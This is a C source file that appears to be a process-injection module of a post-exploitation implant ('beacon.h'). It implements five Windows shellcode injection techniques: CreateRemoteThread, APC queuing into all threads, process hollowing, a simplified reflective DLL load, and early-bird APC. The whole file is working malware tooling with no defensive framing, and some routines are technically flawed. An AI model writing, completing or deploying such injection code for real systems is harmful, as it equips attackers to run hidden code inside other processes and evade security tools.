/*
 * injection.c — Process Injection Techniques
 * Multiple injection methods for post-exploitation
 */

#include "beacon.h"

// ─── Process Injection ────────────────────────────────────────

typedef struct {
    HANDLE hProcess;
    HANDLE hThread;
    LPVOID remote_mem;
    SIZE_T size;
} INJECTION_CONTEXT;

int inject_shellcode_createremotethread(DWORD pid, const unsigned char* shellcode, int size) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return 0;
    
    LPVOID remote_mem = VirtualAllocEx(hProcess, NULL, size,
                                       MEM_RESERVE | MEM_COMMIT,
                                       PAGE_EXECUTE_READWRITE);
    if (!remote_mem) {
        CloseHandle(hProcess);
        return 0;
    }
    
    SIZE_T bytes_written;
    WriteProcessMemory(hProcess, remote_mem, shellcode, size, &bytes_written);
    
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                       (LPTHREAD_START_ROUTINE)remote_mem,
                                       NULL, 0, NULL);
    if (!hThread) {
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 0;
    }
    
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    CloseHandle(hProcess);
    return 1;
}

int inject_shellcode_queue_apc(DWORD pid, const unsigned char* shellcode, int size) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return 0;
    
    LPVOID remote_mem = VirtualAllocEx(hProcess, NULL, size,
                                       MEM_RESERVE | MEM_COMMIT,
                                       PAGE_EXECUTE_READWRITE);
    if (!remote_mem) {
        CloseHandle(hProcess);
        return 0;
    }
    
    SIZE_T bytes_written;
    WriteProcessMemory(hProcess, remote_mem, shellcode, size, &bytes_written);
    
    // Find all threads in the target process
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        THREADENTRY32 te = {0};
        te.dwSize = sizeof(THREADENTRY32);
        if (Thread32First(hSnapshot, &te)) {
            do {
                if (te.th32OwnerProcessID == pid) {
                    HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, te.th32ThreadID);
                    if (hThread) {
                        QueueUserAPC((PAPCFUNC)remote_mem, hThread, 0);
                        CloseHandle(hThread);
                    }
                }
            } while (Thread32Next(hSnapshot, &te));
        }
        CloseHandle(hSnapshot);
    }
    
    CloseHandle(hProcess);
    return 1;
}

int inject_shellcode_process_hollowing(const char* target_exe,
                                        const unsigned char* shellcode,
                                        int size) {
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    
    // Create suspended process
    if (!CreateProcessA(target_exe, NULL, NULL, NULL, FALSE,
                        CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        return 0;
    }
    
    // Get context
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 0;
    }
    
    // Get entry point
#ifdef _M_AMD64
    LPVOID entry_point = (LPVOID)ctx.Rcx;
#else
    LPVOID entry_point = (LPVOID)ctx.Eax;
#endif
    
    // Write shellcode
    SIZE_T bytes_written;
    WriteProcessMemory(pi.hProcess, entry_point, shellcode, size, &bytes_written);
    
    // Resume thread
    ResumeThread(pi.hThread);
    
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 1;
}

int inject_shellcode_reflective(const char* dll_path, DWORD pid) {
    // Reflective DLL injection
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return 0;
    
    // Read DLL
    HANDLE hFile = CreateFileA(dll_path, GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        CloseHandle(hProcess);
        return 0;
    }
    
    DWORD file_size = GetFileSize(hFile, NULL);
    unsigned char* dll_data = malloc(file_size);
    if (!dll_data) {
        CloseHandle(hFile);
        CloseHandle(hProcess);
        return 0;
    }
    
    DWORD bytes_read;
    ReadFile(hFile, dll_data, file_size, &bytes_read, NULL);
    CloseHandle(hFile);
    
    // Allocate remote memory
    LPVOID remote_mem = VirtualAllocEx(hProcess, NULL, file_size,
                                       MEM_RESERVE | MEM_COMMIT,
                                       PAGE_EXECUTE_READWRITE);
    if (!remote_mem) {
        free(dll_data);
        CloseHandle(hProcess);
        return 0;
    }
    
    // Write DLL
    WriteProcessMemory(hProcess, remote_mem, dll_data, file_size, &bytes_read);
    
    // Find ReflectiveLoader export
    // Simplified: just create remote thread at DLL entry
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                       (LPTHREAD_START_ROUTINE)remote_mem,
                                       NULL, 0, NULL);
    
    free(dll_data);
    if (hThread) {
        WaitForSingleObject(hThread, INFINITE);
        CloseHandle(hThread);
    }
    CloseHandle(hProcess);
    return 1;
}

int inject_shellcode_early_bird(DWORD pid, const unsigned char* shellcode, int size) {
    // Early Bird injection (APC + suspend)
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return 0;
    
    LPVOID remote_mem = VirtualAllocEx(hProcess, NULL, size,
                                       MEM_RESERVE | MEM_COMMIT,
                                       PAGE_EXECUTE_READWRITE);
    if (!remote_mem) {
        CloseHandle(hProcess);
        return 0;
    }
    
    SIZE_T bytes_written;
    WriteProcessMemory(hProcess, remote_mem, shellcode, size, &bytes_written);
    
    // Get first thread in process
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        THREADENTRY32 te = {0};
        te.dwSize = sizeof(THREADENTRY32);
        if (Thread32First(hSnapshot, &te)) {
            do {
                if (te.th32OwnerProcessID == pid) {
                    HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, te.th32ThreadID);
                    if (hThread) {
                        // Suspend thread
                        SuspendThread(hThread);
                        // Queue APC
                        QueueUserAPC((PAPCFUNC)remote_mem, hThread, 0);
                        // Resume
                        ResumeThread(hThread);
                        CloseHandle(hThread);
                        break;
                    }
                }
            } while (Thread32Next(hSnapshot, &te));
        }
        CloseHandle(hSnapshot);
    }
    
    CloseHandle(hProcess);
    return 1;
}
